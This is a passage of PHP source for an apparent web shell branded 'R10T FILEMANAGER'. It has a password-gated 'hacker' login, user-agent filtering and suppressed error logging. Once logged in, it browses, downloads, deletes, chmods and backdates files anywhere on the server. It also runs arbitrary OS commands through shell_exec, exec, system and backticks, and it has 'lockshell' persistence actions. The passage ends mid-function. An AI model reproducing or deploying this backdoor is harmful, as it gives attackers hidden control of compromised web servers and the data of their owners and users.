<?php
// ============================================
// MATIKAN SEMUA ERROR & OUTPUT BUFFER
// ============================================
error_reporting(0);
ini_set('display_errors', 0);
ini_set('log_errors', 0);

// HAPUS SEMUA OUTPUT BUFFER
while (ob_get_level()) ob_end_clean();
ob_start();

// HAPUS BOM (Byte Order Mark) jika ada
if (ob_get_length()) {
    $content = ob_get_clean();
    // Cek BOM (EF BB BF)
    if (substr($content, 0, 3) === "\xEF\xBB\xBF") {
        $content = substr($content, 3);
    }
    ob_start();
    echo $content;
}


$hashed_password = '$2a$12$UaR2G6mZ9AxN7pdVU31t8ufJO5z/9fIBOlRtAmebldyHZhYbBN8jS';
$allowed_agents = [
    'linux'   => true,
    'windows' => true,
    'mac'     => false,
    'android' => false,
    'iphone'  => false
];

$demo_mode = false;
$login = true;
?>
<?php
session_start();

if ($login === false) {
    if (!isset($_SESSION['hacker_logged_in'])) {
        $_SESSION['hacker_logged_in'] = true;
        $_SESSION['hacker_login_time'] = time();
    }
}
elseif ($login === true && !isset($_SESSION['hacker_logged_in'])) {

    $user_agent = strtolower($_SERVER['HTTP_USER_AGENT'] ?? '');

    $is_allowed = false;

    foreach ($allowed_agents as $agent => $status) {
        if ($status && strpos($user_agent, $agent) !== false) {
            $is_allowed = true;
            break;
        }
    }

    if (!$is_allowed) {
        die("ACCESS DENIED");
    }

    if (isset($_POST['hacker_password'])) {
        if (password_verify($_POST['hacker_password'], $hashed_password)) {
            $_SESSION['hacker_logged_in'] = true;
            $_SESSION['hacker_login_time'] = time();
            header("Location: " . $_SERVER['PHP_SELF']);
            exit;
        } else {
            $login_error = "USE YOUR FUCKIN BRAIN HOMIES :)";
        }
    }
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>⚡ R10T FILEMANAGER ⚡</title>
    <style>
    @import url('https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap');
    * { margin: 0; padding: 0; box-sizing: border-box; }
    body { background: #0a0f0f; font-family: 'Share Tech Mono', monospace; min-height: 100vh; display: flex; justify-content: center; align-items: center; position: relative; overflow: hidden; }
    @keyframes matrix { 0% { transform: translateY(-100%); } 100% { transform: translateY(100%); } }
    .glitch-effect { position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: repeating-linear-gradient( 90deg, transparent, rgba(0,255,0,0.02) 2px, transparent 4px ); pointer-events: none; z-index: 1; animation: glitch-scan 8s linear infinite; }
    @keyframes glitch-scan { 0% { background-position: 0 0; } 100% { background-position: 20px 0; } }
    .login-container { position: relative; z-index: 10; width: 100%; max-width: 500px; padding: 20px; perspective: 1000px; }
    .terminal { background: rgba(10, 20, 10, 0.95); border: 3px solid #00ff00; box-shadow: 0 0 30px rgba(0,255,0,0.3), 0 0 60px rgba(0,255,0,0.1), inset 0 0 30px rgba(0,255,0,0.2); border-radius: 12px; padding: 40px; position: relative; backdrop-filter: blur(10px); transform-style: preserve-3d; animation: terminal-glow 2s ease-in-out infinite alternate; }
    @keyframes terminal-glow { from { box-shadow: 0 0 30px rgba(0,255,0,0.3), 0 0 60px rgba(0,255,0,0.1); } to { box-shadow: 0 0 50px rgba(0,255,0,0.5), 0 0 90px rgba(0,255,0,0.2); } }
    .terminal::before { content: ""; position: absolute; top: -2px; left: -2px; right: -2px; bottom: -2px; background: linear-gradient(45deg, #00ff00, transparent 30%, transparent 70%, #00ff00); border-radius: 14px; z-index: -1; opacity: 0.3; animation: border-glitch 3s infinite; }
    @keyframes border-glitch { 0%, 100% { opacity: 0.3; transform: scale(1); } 50% { opacity: 0.5; transform: scale(1.02); } }
    .crt-lines { position: absolute; top: 0; left: 0; right: 0; bottom: 0; background: repeating-linear-gradient( 0deg, rgba(0,0,0,0.1) 0px, rgba(0,255,0,0.05) 2px, rgba(0,0,0,0.1) 4px ); border-radius: 12px; pointer-events: none; z-index: 2; }
    .header { text-align: center; margin-bottom: 30px; position: relative; }
    .header h1 { color: #00ff00; font-size: 32px; letter-spacing: 8px; text-shadow: 0 0 20px #00ff00, 0 0 40px #00ff00, 0 0 60px #00ff00; animation: flicker 3s infinite; margin-bottom: 15px; word-break: break-word; }
    .mb-5 { margin-bottom: 0.5rem; }
    @keyframes flicker { 0%, 19%, 21%, 23%, 25%, 54%, 56%, 100% { text-shadow: 0 0 20px #00ff00, 0 0 40px #00ff00, 0 0 60px #00ff00; } 20%, 24%, 55% { text-shadow: none; } }
    .subtitle { color: #00ff00; font-size: 16px; opacity: 0.9; border-top: 2px solid #00ff00; border-bottom: 2px solid #00ff00; padding: 12px 0; letter-spacing: 4px; text-transform: uppercase; }
    .status-panel { background: rgba(0, 20, 0, 0.6); border-left: 5px solid #00ff00; padding: 15px; margin-bottom: 30px; color: #00ff00; font-size: 14px; border-radius: 0 8px 8px 0; position: relative; overflow: hidden; }
    .status-panel::after { content: ">>>"; position: absolute; right: 15px; top: 50%; transform: translateY(-50%); color: #00ff00; opacity: 0.5; animation: pulse 1s infinite; }
    @keyframes pulse { 0%, 100% { opacity: 0.5; } 50% { opacity: 1; } }
    .blink-led { display: inline-block; width: 12px; height: 12px; background: #00ff00; border-radius: 50%; box-shadow: 0 0 15px #00ff00; animation: blink 1s infinite; margin-right: 10px; }
    @keyframes blink { 0%, 100% { opacity: 1; } 50% { opacity: 0.3; } }
    .input-group { margin-bottom: 25px; position: relative; }
    .input-label { display: block; color: #00ff00; margin-bottom: 12px; font-size: 16px; letter-spacing: 3px; text-transform: uppercase; display: flex; align-items: center; gap: 10px; }
    .input-label i { color: #00ff00; font-size: 18px; }
    .password-wrapper { position: relative; display: flex; align-items: center; background: rgba(0, 30, 0, 0.8); border: 2px solid #00ff00; border-radius: 6px; transition: all 0.3s; }
    .password-wrapper:focus-within { border-color: #00ff00; box-shadow: 0 0 25px rgba(0, 255, 0, 0.4); background: rgba(0, 50, 0, 0.9); }
    .prefix { padding: 14px 18px; color: #00ff00; font-size: 20px; border-right: 2px solid rgba(0, 255, 0, 0.3); text-shadow: 0 0 10px #00ff00; }
    input[type="password"] { flex: 1; background: transparent; border: none; color: #00ff00; padding: 14px 18px; font-family: 'Share Tech Mono', monospace; font-size: 18px; outline: none; letter-spacing: 4px; }
    input[type="password"]::placeholder { color: rgba(0, 255, 0, 0.3); letter-spacing: 2px; }
    .hint { margin-top: 10px; color: rgba(0, 255, 0, 0.6); font-size: 12px; display: flex; align-items: center; gap: 8px; }
    .login-btn { width: 100%; background: transparent; border: 3px solid #00ff00; color: #00ff00; padding: 16px; font-family: 'Share Tech Mono', monospace; font-size: 20px; font-weight: bold; letter-spacing: 8px; text-transform: uppercase; cursor: pointer; transition: all 0.3s; position: relative; overflow: hidden; border-radius: 6px; margin-top: 20px; }
    .login-btn:hover { background: rgba(0, 255, 0, 0.2); box-shadow: 0 0 40px rgba(0, 255, 0, 0.4); text-shadow: 0 0 15px #00ff00; transform: translateY(-2px); }
    .login-btn::before { content: "⚡"; position: absolute; left: -30px; transition: all 0.3s; font-size: 20px; }
    .login-btn:hover::before { left: 20px; }
    .error-message { background: rgba(255, 0, 0, 0.15); border-left: 6px solid #ff0000; color: #ff6b6b; padding: 16px; margin-bottom: 25px; font-size: 15px; display: flex; align-items: center; gap: 12px; border-radius: 0 8px 8px 0; text-shadow: 0 0 8px rgba(255, 0, 0, 0.5); animation: shake 0.5s ease-in-out; }
    .system-stats { margin-top: 30px; padding-top: 20px; border-top: 1px solid rgba(0, 255, 0, 0.3); display: grid; grid-template-columns: repeat(3, 1fr); gap: 15px; color: #00ff00; font-size: 12px; }
    .stat-item { text-align: center; padding: 10px; background: rgba(0, 255, 0, 0.05); border-radius: 4px; }
    .stat-value { font-size: 16px; font-weight: bold; color: #00ff00; text-shadow: 0 0 10px #00ff00; margin-top: 5px; }
    .footer { margin-top: 25px; color: rgba(0, 255, 0, 0.4); font-size: 11px; text-align: center; letter-spacing: 2px; }
    @media (max-width: 600px) { .login-container { padding: 10px; } .terminal { padding: 25px; } .header h1 { font-size: 24px; letter-spacing: 4px; } .login-btn { letter-spacing: 4px; } }
    </style>
</head>
<body>
    <div class="matrix-bg"></div>
    <div class="glitch-effect"></div>
    <div class="login-container">
        <div class="terminal">
            <div class="crt-lines"></div>
            <div class="header">
                <div class="subtitle">R10TEXEC</div>
            </div>
            <?php if (isset($login_error)): ?>
                <div class="error-message">
                    <span style="font-size: 20px;">⚠️</span>
                    <div style="flex: 1;">
                        <strong>FUCK YOU BITCH</strong><br>
                        <?php echo htmlspecialchars($login_error); ?>
                    </div>
                </div>
            <?php endif; ?>
            <form method="POST" action="" autocomplete="off">
                <div class="input-group">
                    <div class="input-label">
                        <i class="fas fa-lock"></i>
                        <span>MASTER PASSWORD</span>
                    </div>
                    <div class="password-wrapper">
                        <span class="prefix">#</span>
                        <input type="password" name="hacker_password" placeholder="************" autofocus required >
                    </div>
                </div>
                <button type="submit" class="login-btn">LOGIN</button>
            </form>
        </div>
    </div>
    <script>
        document.querySelector('input[type="password"]').addEventListener('focus', function() {
            this.parentElement.style.transform = 'translateX(2px)';
            setTimeout(() => { this.parentElement.style.transform = 'translateX(-2px)'; }, 50);
            setTimeout(() => { this.parentElement.style.transform = 'translateX(0)'; }, 100);
        });
    </script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/js/all.min.js"></script>
</body>
</html>
<?php
    exit;
}

$logout_button = '<a href="?logout=1" onclick="return confirm(\'Exit secure session?\')"
    class="btn btn-danger ml-2" style="background: #dc2626;">
    <i class="fas fa-sign-out-alt mr-2"></i>EXIT
</a>';

if (isset($_GET['logout'])) {
    session_destroy();
    header("Location: " . $_SERVER['PHP_SELF']);
    exit;
}

$demo_message = '🔒 DEMO MODE: Ini Demo Mode Mohon Pengertiannya';

error_reporting(0);
@set_time_limit(0);
session_start();

$isWindows = (strtoupper(substr(PHP_OS, 0, 3)) === 'WIN');
$directorySeparator = $isWindows ? '\\' : '/';

function normalizePath($path, $isWindows) {
    if ($isWindows) {
        $path = str_replace('/', '\\', $path);
        if (preg_match('/^[a-zA-Z]:\\\\?$/', $path)) {
            return rtrim($path, '\\') . '\\';
        }
        if (preg_match('/^[a-zA-Z]:\\\\$/', $path)) {
            return $path;
        }
        $path = preg_replace('/\\\\+/', '\\', $path);
    }
    return $path;
}

function getRealPath($path, $isWindows) {
    if ($isWindows) {
        $path = normalizePath($path, $isWindows);
        if (preg_match('/^[a-zA-Z]:\\\\$/', $path)) {
            return $path;
        }
        $real = realpath($path);
        if ($real !== false) {
            return normalizePath($real, $isWindows);
        }
        return $path;
    } else {
        return realpath($path) ?: $path;
    }
}

function joinPaths($base, $path, $isWindows) {
    if ($isWindows) {
        $base = rtrim($base, '\\/');
        $path = ltrim($path, '\\/');
        return $base . '\\' . $path;
    } else {
        $base = rtrim($base, '/');
        $path = ltrim($path, '/');
        return $base . '/' . $path;
    }
}

$scriptDir = realpath(__DIR__) ?: __DIR__;
if ($isWindows) {
    $scriptDir = normalizePath($scriptDir, $isWindows);
}

if (!isset($_SESSION['fm_current_dir']) || !is_dir($_SESSION['fm_current_dir'])) {
    $_SESSION['fm_current_dir'] = $scriptDir;
}

if (!isset($_SESSION['terminal_current_dir']) || !is_dir($_SESSION['terminal_current_dir'])) {
    $_SESSION['terminal_current_dir'] = $scriptDir;
}

if (isset($_GET['fm_dir'])) {
    $newDir = urldecode($_GET['fm_dir']);
    $newDir = getRealPath($newDir, $isWindows);
    if (is_dir($newDir)) {
        $_SESSION['fm_current_dir'] = $newDir;
        setcookie('fm_current_dir', $newDir, time() + (86400 * 30), "/");
    }
}

if (isset($_GET['terminal_dir'])) {
    $newDir = urldecode($_GET['terminal_dir']);
    $newDir = getRealPath($newDir, $isWindows);
    if (is_dir($newDir)) {
        $_SESSION['terminal_current_dir'] = $newDir;
        setcookie('terminal_current_dir', $newDir, time() + (86400 * 30), "/");
    }
}

function buildBreadcrumbs($dir, $isWindows) {
    $dir = normalizePath($dir, $isWindows);
    if ($isWindows) {
        $html = [];
        $scriptOriginalDir = normalizePath(realpath(__DIR__) ?: __DIR__, true);
        $html[] = '<a href="#" data-fm-dir="' . htmlspecialchars($scriptOriginalDir) . '"
                    class="text-blue-400 hover:text-blue-300 inline-flex items-center"
                    title="Go to script directory (HOME)">
                    <i class="fas fa-home mr-1"></i>
                  </a>';
        if (preg_match('/^([a-zA-Z]):\\\\$/', $dir, $matches)) {
            $html[] = '<span class="text-blue-400 font-semibold ml-1">' . htmlspecialchars($dir) . '</span>';
            return implode(' ', $html);
        }
        $parts = explode('\\', trim($dir, '\\'));
        $driveLetter = $parts[0];
        $path = '';
        $html[] = '<a href="#" data-fm-dir="' . htmlspecialchars($driveLetter . '\\') . '"
                    class="text-blue-400 hover:text-blue-300 font-semibold ml-1">' . htmlspecialchars($driveLetter) . '</a>';
        for ($i = 1; $i < count($parts); $i++) {
            $path .= '\\' . $parts[$i];
            $fullPath = $driveLetter . $path;
            $html[] = '<span class="text-gray-400 mx-1">\\</span>';
            $html[] = '<a href="#" data-fm-dir="' . htmlspecialchars($fullPath . '\\') . '"
                        class="text-blue-400 hover:text-blue-300">'
                        . htmlspecialchars($parts[$i]) .
                      '</a>';
        }
        return implode('', $html);
    } else {
        $currentDir = realpath($dir) ?: $dir;
        $scriptOriginalDir = realpath(__DIR__) ?: __DIR__;
        $html = [];
        $html[] = '<a href="#" data-fm-dir="' . htmlspecialchars($scriptOriginalDir) . '"
                    class="text-blue-400 hover:text-blue-300 inline-flex items-center"
                    title="Go to script directory">
                    <i class="fas fa-home mr-1"></i>
                  </a>';
        $html[] = '<a href="#" data-fm-dir="/"
                    class="text-blue-400 hover:text-blue-300 font-semibold">/</a>';
        if ($currentDir === '/' || $currentDir === '') {
            return implode(' ', $html);
        }
        $parts = array_filter(explode('/', trim($currentDir, '/')));
        $path = '';
        $isFirst = true;
        foreach ($parts as $part) {
            $path .= '/' . $part;
            if (!$isFirst) {
                $html[] = '<span class="text-gray-400 mx-1">/</span>';
            }
            $html[] = '<a href="#" data-fm-dir="' . htmlspecialchars($path) . '"
                        class="text-blue-400 hover:text-blue-300">'
                        . htmlspecialchars($part) .
                      '</a>';
            $isFirst = false;
        }
        return implode('', $html);
    }
}

function getFMAbsolutePath($path, $isWindows) {
    $currentDir = $_SESSION['fm_current_dir'] ?? __DIR__;
    if ($isWindows) {
        $currentDir = normalizePath($currentDir, $isWindows);
    }
    if (empty($path) || $path == '.') {
        return getRealPath($currentDir, $isWindows) ?: $currentDir;
    }
    if ($path == '..') {
        $parent = dirname($currentDir);
        return getRealPath($parent, $isWindows) ?: $parent;
    }
    $path = urldecode($path);
    $path = str_replace("\0", "", $path);
    if ($isWindows) {
        if (preg_match('/^[a-zA-Z]:\\\\/', $path)) {
            return getRealPath($path, $isWindows);
        }
        $fullPath = rtrim($currentDir, '\\') . '\\' . ltrim($path, '\\');
        return getRealPath($fullPath, $isWindows);
    } else {
        if ($path[0] !== '/') {
            $path = rtrim($currentDir, '/') . '/' . ltrim($path, '/');
        }
        $real = realpath($path);
        return $real ?: $path;
    }
}

function getTerminalAbsolutePath($path, $isWindows) {
    $currentDir = $_SESSION['terminal_current_dir'] ?? __DIR__;
    if ($isWindows) {
        $currentDir = normalizePath($currentDir, $isWindows);
    }
    if (empty($path) || $path == '.') {
        return getRealPath($currentDir, $isWindows) ?: $currentDir;
    }
    if ($path == '..') {
        $parent = dirname($currentDir);
        return getRealPath($parent, $isWindows) ?: $parent;
    }
    $path = urldecode($path);
    $path = str_replace("\0", "", $path);
    if ($isWindows) {
        if (preg_match('/^[a-zA-Z]:\\\\/', $path)) {
            return getRealPath($path, $isWindows);
        }
        $fullPath = rtrim($currentDir, '\\') . '\\' . ltrim($path, '\\');
        return getRealPath($fullPath, $isWindows);
    } else {
        if ($path[0] !== '/') {
            $path = rtrim($currentDir, '/') . '/' . ltrim($path, '/');
        }
        $real = realpath($path);
        return $real ?: $path;
    }
}

function getFileIcon($name, $isDir, $ext = '') {
    if ($isDir) return '<i class="fas fa-folder text-yellow-500"></i>';
    if ($name === '.htaccess') return '<i class="fas fa-lock text-red-400"></i>';
    if ($name === '.env') return '<i class="fas fa-secret text-green-400"></i>';
    if ($name === 'Dockerfile') return '<i class="fab fa-docker text-blue-400"></i>';
    if ($name === 'Makefile') return '<i class="fas fa-tasks text-purple-400"></i>';
    if ($name === 'composer.json' || $name === 'composer.lock') return '<i class="fab fa-php text-purple-400"></i>';
    if ($name === 'package.json' || $name === 'package-lock.json') return '<i class="fab fa-npm text-red-400"></i>';
    if ($name === 'yarn.lock') return '<i class="fab fa-yarn text-blue-400"></i>';
    $ext = strtolower($ext);
    $icons = [
        'php' => 'fab fa-php text-purple-500',
        'js' => 'fab fa-js text-yellow-400',
        'ts' => 'fab fa-js text-blue-400',
        'jsx' => 'fab fa-react text-cyan-400',
        'tsx' => 'fab fa-react text-cyan-400',
        'vue' => 'fab fa-vuejs text-green-400',
        'css' => 'fab fa-css3-alt text-blue-400',
        'scss|sass|less' => 'fab fa-sass text-pink-400',
        'html|htm' => 'fab fa-html5 text-orange-500',
        'xml|xsd|xslt' => 'fas fa-code text-blue-400',
        'json' => 'fas fa-brackets-curly text-yellow-400',
        'yaml|yml' => 'fas fa-code-branch text-green-400',
        'py' => 'fab fa-python text-blue-300',
        'rb' => 'fas fa-gem text-red-400',
        'go' => 'fab fa-golang text-blue-400',
        'rs' => 'fas fa-crab text-orange-400',
        'c|cpp|h|hpp' => 'fas fa-microchip text-blue-400',
        'java' => 'fab fa-java text-red-400',
        'kt|kts' => 'fab fa-kotlin text-purple-400',
        'swift' => 'fab fa-swift text-orange-400',
        'sql' => 'fas fa-database text-orange-400',
        'r' => 'fas fa-chart-line text-blue-400',
        'lua' => 'fas fa-gamepad text-blue-400',
        'pl|pm' => 'fas fa-code text-blue-400',
        'ex|exs' => 'fas fa-code text-purple-400',
        'htaccess|htpasswd' => 'fas fa-shield-alt text-red-400',
        'ini|conf|cfg' => 'fas fa-sliders-h text-gray-400',
        'env' => 'fas fa-secret text-green-400',
        'xml' => 'fas fa-code text-blue-400',
        'toml' => 'fas fa-cog text-gray-400',
        'jpg|jpeg|png|gif|bmp|svg|webp|ico|tiff|heic' => 'fas fa-image text-green-500',
        'zip|rar|7z|tar|gz|bz2|xz|tgz|zst' => 'fas fa-file-archive text-red-500',
        'pdf' => 'fas fa-file-pdf text-red-400',
        'doc|docx' => 'fas fa-file-word text-blue-500',
        'xls|xlsx|csv' => 'fas fa-file-excel text-green-400',
        'ppt|pptx' => 'fas fa-file-powerpoint text-orange-400',
        'mp3|wav|ogg|flac|aac|m4a' => 'fas fa-file-audio text-purple-400',
        'mp4|avi|mov|mkv|wmv|flv|webm|mpeg' => 'fas fa-file-video text-purple-300',
        'txt|log|md|markdown' => 'fas fa-file-alt text-gray-400',
        'csv' => 'fas fa-table text-green-400',
        'sh|bash|zsh|fish' => 'fas fa-terminal text-green-400',
        'bat|cmd|ps1' => 'fas fa-windows text-blue-400',
        'vbs' => 'fas fa-code text-blue-400',
        'exe|msi' => 'fas fa-cog text-red-500',
        'dll|sys|so|dylib' => 'fas fa-cogs text-red-400',
        'appimage' => 'fas fa-box text-green-400',
        'deb' => 'fab fa-ubuntu text-orange-400',
        'rpm' => 'fab fa-redhat text-red-400',
        'dockerfile' => 'fab fa-docker text-blue-400',
        'makefile' => 'fas fa-tasks text-purple-400',
        'dockerignore' => 'fab fa-docker text-gray-400',
        'gitignore|gitattributes' => 'fab fa-git-alt text-orange-400',
        'pem|crt|key|cer' => 'fas fa-key text-yellow-400',
        'pub' => 'fas fa-key text-blue-400',
        'ttf|otf|woff|woff2|eot' => 'fas fa-font text-gray-400',
        'stl|obj|fbx|blend|3ds' => 'fas fa-cube text-blue-400',
        'sqlite|db' => 'fas fa-database text-green-400',
        'sql' => 'fas fa-database text-orange-400',
        'bak|backup' => 'fas fa-history text-gray-400'
    ];
    foreach ($icons as $pattern => $icon) {
        $exts = explode('|', $pattern);
        if (in_array($ext, $exts)) {
            return '<i class="' . $icon . '"></i>';
        }
    }
    return '<i class="fas fa-file text-gray-400"></i>';
}

function formatSize($bytes) {
    if ($bytes == 0) return '0 B';
    $units = ['B', 'KB', 'MB', 'GB', 'TB'];
    $i = floor(log($bytes, 1024));
    return round($bytes / pow(1024, $i), 2) . ' ' . $units[$i];
}

function changePermissions($path, $mode) {
    if (!file_exists($path)) return false;
    if (strtoupper(substr(PHP_OS, 0, 3)) === 'WIN') {
        if ($mode == '0444' || $mode == '444') {
            return @chmod($path, 0444);
        } else {
            return @chmod($path, 0666);
        }
    }
    if (is_string($mode) && preg_match('/^[0-7]{3,4}$/', $mode)) {
        $mode = octdec($mode);
    }
    return @chmod($path, $mode);
}

function changeTimestamp($path, $timestamp) {
    if (!file_exists($path)) return false;
    if (is_string($timestamp)) {
        $timestamp = strtotime($timestamp);
    }
    return @touch($path, $timestamp, $timestamp);
}

function getUploadError($errorCode) {
    $errors = [
        UPLOAD_ERR_OK => 'No error',
        UPLOAD_ERR_INI_SIZE => 'File exceeds upload_max_filesize',
        UPLOAD_ERR_FORM_SIZE => 'File exceeds MAX_FILE_SIZE in form',
        UPLOAD_ERR_PARTIAL => 'File partially uploaded',
        UPLOAD_ERR_NO_FILE => 'No file uploaded',
        UPLOAD_ERR_NO_TMP_DIR => 'Missing temporary folder',
        UPLOAD_ERR_CANT_WRITE => 'Failed to write to disk',
        UPLOAD_ERR_EXTENSION => 'PHP extension stopped upload'
    ];
    return $errors[$errorCode] ?? 'Unknown upload error';
}

function deleteRecursive($dir, $isWindows) {
    if (!file_exists($dir)) return true;
    if (!is_dir($dir)) {
        if ($isWindows) {
            @chmod($dir, 0666);
        }
        return @unlink($dir);
    }
    $items = @scandir($dir);
    if ($items === false) return false;
    foreach ($items as $item) {
        if ($item == '.' || $item == '..') continue;
        $path = $dir . '/' . $item;
        if ($isWindows) {
            $path = str_replace('/', '\\', $path);
        }
        if (is_dir($path)) {
            if (!deleteRecursive($path, $isWindows)) return false;
        } else {
            if ($isWindows) {
                @chmod($path, 0666);
            }
            if (!@unlink($path)) return false;
        }
    }
    if ($isWindows) {
        @chmod($dir, 0777);
    }
    return @rmdir($dir);
}

function addFolderToZip($folder, &$zipFile, $zipPath) {
    if (!is_dir($folder)) return;
    $items = @scandir($folder);
    if ($items === false) return;
    foreach ($items as $item) {
        if ($item == '.' || $item == '..') continue;
        $path = $folder . '/' . $item;
        $localPath = $zipPath . $item;
        if (is_dir($path)) {
            $zipFile->addEmptyDir($localPath);
            addFolderToZip($path, $zipFile, $localPath . '/');
        } else {
            $zipFile->addFile($path, $localPath);
        }
    }
}

function executeWindowsCommand($command, $path) {
    $output = '';
    $return_var = 0;
    if (preg_match('/^\s*cd\s+(.+)$/', $command, $matches)) {
        $new_dir = trim($matches[1], " \t\n\r\0\x0B\"'");
        if ($new_dir === '~' || $new_dir === '~/' || $new_dir === '$HOME') {
            $new_dir = getenv('USERPROFILE') ?: 'C:\\';
        } elseif ($new_dir === '-' || $new_dir === '..') {
        } else {
            if (!preg_match('/^[a-zA-Z]:\\\\/', $new_dir)) {
                $new_dir = rtrim($path, '\\') . '\\' . ltrim($new_dir, '\\');
            }
            $new_dir = str_replace('/', '\\', $new_dir);
            $real = realpath($new_dir);
            if ($real && is_dir($real)) {
                return ['output' => '', 'dir' => $real, 'changed' => true];
            } else {
                return ['output' => "cd: {$matches[1]}: No such file or directory\n", 'changed' => false];
            }
        }
    }
    if (strpos($command, 'dir') === 0) {
        $command = str_replace('dir', 'dir', $command);
    }
    $fullCommand = 'cmd /c "' . $command . '" 2>&1';
    if (function_exists('shell_exec') && !in_array('shell_exec', explode(',', ini_get('disable_functions')))) {
        $output = @shell_exec($fullCommand);
    }
    if (empty($output) && function_exists('exec')) {
        $outputArray = [];
        @exec($fullCommand, $outputArray, $return_var);
        $output = implode("\n", $outputArray);
    }
    if (empty($output) && function_exists('system')) {
        ob_start();
        @system($fullCommand, $return_var);
        $output = ob_get_clean();
    }
    if (empty($output)) {
        $output = @`$fullCommand`;
    }
    if (trim($output) === '') {
        $output = "(no output)";
    }
    return ['output' => $output, 'dir' => $path, 'changed' => false, 'return_var' => $return_var];
}

// ============================================
// FUNGSI SEND JSON (UNTUK MENJAMIN RESPONSE VALID)
// ============================================
function sendJSON($data) {
    // Bersihkan semua buffer
    while (ob_get_level()) ob_end_clean();
    ob_start();
    
    // Set header
    header('Content-Type: application/json');
    header('X-Content-Type-Options: nosniff');
    
    // Encode JSON
    $json = json_encode($data);
    
    // Jika JSON error, kirim error
    if ($json === false) {
        $json = json_encode(['error' => 'JSON encode error: ' . json_last_error_msg()]);
    }
    
    // Kirim response
    echo $json;
    exit;
}

if (isset($_GET['action'])) {
    // Bersihkan semua output buffer
    while (ob_get_level()) ob_end_clean();
    ob_start();
    header('Content-Type: application/json');
    
    $action = $_GET['action'];
    $write_actions = [
        'download', 'view', 'save', 'delete', 'deletemultiple',
        'rename', 'mkdir', 'touch', 'chmod', 'touchdate', 'upload',
        'zip', 'unzip', 'execute', 'getinfo', 'move', 'copy',
        'lockshell', 'unlockshell'
    ];
    if ($demo_mode && in_array($action, $write_actions)) {
        sendJSON([
            'error' => $demo_message,
            'demo_mode' => true
        ]);
    }
    switch ($action) {
        case 'list':
            $dir = $_GET['dir'] ?? $_SESSION['fm_current_dir'];
            $path = getFMAbsolutePath($dir, $isWindows);
            if (!$path || !is_dir($path)) {
                sendJSON(['error' => 'Invalid directory']);
            }
            $_SESSION['fm_current_dir'] = $path;
            setcookie('fm_current_dir', $path, time() + (86400 * 30), "/");
            $files = @scandir($path);
            if ($files === false) {
                sendJSON(['error' => 'Cannot scan directory']);
            }
            $items = [];
            if ($path != '/' && dirname($path) != $path) {
                $parent = dirname($path);
                if ($isWindows) {
                    $parent = normalizePath($parent, $isWindows);
                }
                $owner = $group = '-';
                if (function_exists('posix_getpwuid') && function_exists('posix_getgrgid')) {
                    $ownerInfo = @posix_getpwuid(fileowner($parent));
                    $groupInfo = @posix_getgrgid(filegroup($parent));
                    $owner = $ownerInfo['name'] ?? fileowner($parent);
                    $group = $groupInfo['name'] ?? filegroup($parent);
                } elseif ($isWindows) {
                    $owner = 'Windows';
                    $group = 'Users';
                }
                $items[] = [
                    'name' => '..',
                    'path' => $parent,
                    'type' => 'dir',
                    'size' => 0,
                    'size_fmt' => '-',
                    'modified' => @filemtime($parent) ?: time(),
                    'permissions' => $isWindows ? 'rwx' : substr(sprintf('%o', @fileperms($parent)), -4),
                    'icon' => '<i class="fas fa-level-up-alt text-blue-500"></i>',
                    'writable' => @is_writable($parent),
                    'owner' => $owner,
                    'group' => $group,
                    'shell_locked' => false
                ];
            }
            foreach ($files as $file) {
                if ($file == '.' || $file == '..') continue;
                $fullPath = $path . ($isWindows ? '\\' : '/') . $file;
                $isDir = @is_dir($fullPath);
                $size = $isDir ? 0 : (@filesize($fullPath) ?: 0);
                $ext = $isDir ? '' : strtolower(pathinfo($file, PATHINFO_EXTENSION));
                $owner = $group = '-';
                if (function_exists('posix_getpwuid') && function_exists('posix_getgrgid')) {
                    $ownerInfo = @posix_getpwuid(fileowner($fullPath));
                    $groupInfo = @posix_getgrgid(filegroup($fullPath));
                    $owner = $ownerInfo['name'] ?? fileowner($fullPath);
                    $group = $groupInfo['name'] ?? filegroup($fullPath);
                } elseif ($isWindows) {
                    $owner = 'Windows';
                    $group = 'Users';
                }
                $perms = $isWindows ? 'rwx' : substr(sprintf('%o', @fileperms($fullPath)), -4);
                
                // Cek apakah file/folder di-lock dengan background process
                $sessionDir = sys_get_temp_dir() . "/.sessions";
                $fileHash = md5($fullPath);
                $isShellLocked = false;
                
                if ($isDir) {
                    $handlerFile = $sessionDir . "/" . $fileHash . "-folder-handler";
                    $isShellLocked = file_exists($handlerFile);
                } else {
                    $handlerFile = $sessionDir . "/" . $fileHash . "-handler";
                    $isShellLocked = file_exists($handlerFile);
                }
                
                $items[] = [
                    'name' => $file,
                    'path' => $fullPath,
                    'type' => $isDir ? 'dir' : 'file',
                    'size' => $size,
                    'size_fmt' => $isDir ? '-' : formatSize($size),
                    'modified' => @filemtime($fullPath) ?: time(),
                    'permissions' => $perms,
                    'icon' => getFileIcon($file, $isDir, $ext),
                    'ext' => $ext,
                    'writable' => @is_writable($fullPath),
                    'owner' => $owner,
                    'group' => $group,
                    'shell_locked' => $isShellLocked,
                    'is_dir' => $isDir
                ];
            }
            usort($items, function($a, $b) {
                if ($a['name'] == '..') return -1;
                if ($b['name'] == '..') return 1;
                if ($a['type'] == $b['type']) return strcasecmp($a['name'], $b['name']);
                return $a['type'] == 'dir' ? -1 : 1;
            });
            $total = @disk_total_space($path);
            $free = @disk_free_space($path);
            $used = $total ? $total - $free : 0;
            $percent = $total ? round(($used / $total) * 100, 2) : 0;
            sendJSON([
                'success' => true,
                'path' => $path,
                'breadcrumbs' => buildBreadcrumbs($path, $isWindows),
                'files' => $items,
                'disk' => [
                    'total' => $total ? formatSize($total) : 'N/A',
                    'used' => $total ? formatSize($used) : 'N/A',
                    'free' => $free ? formatSize($free) : 'N/A',
                    'percent' => $percent
                ]
            ]);
            break;
        case 'download':
            $file = $_GET['file'] ?? '';
            $path = getFMAbsolutePath($file, $isWindows);
            if (!$path || !is_file($path)) {
                header('HTTP/1.1 404 Not Found');
                exit;
            }
            header('Content-Type: application/octet-stream');
            header('Content-Disposition: attachment; filename="' . basename($path) . '"');
            header('Content-Length: ' . filesize($path));
            readfile($path);
            exit;
        case 'view':
            $file = $_GET['file'] ?? '';
            $raw = isset($_GET['raw']) && $_GET['raw'] == '1';
            $path = getFMAbsolutePath($file, $isWindows);
            if (!$path || !is_file($path)) {
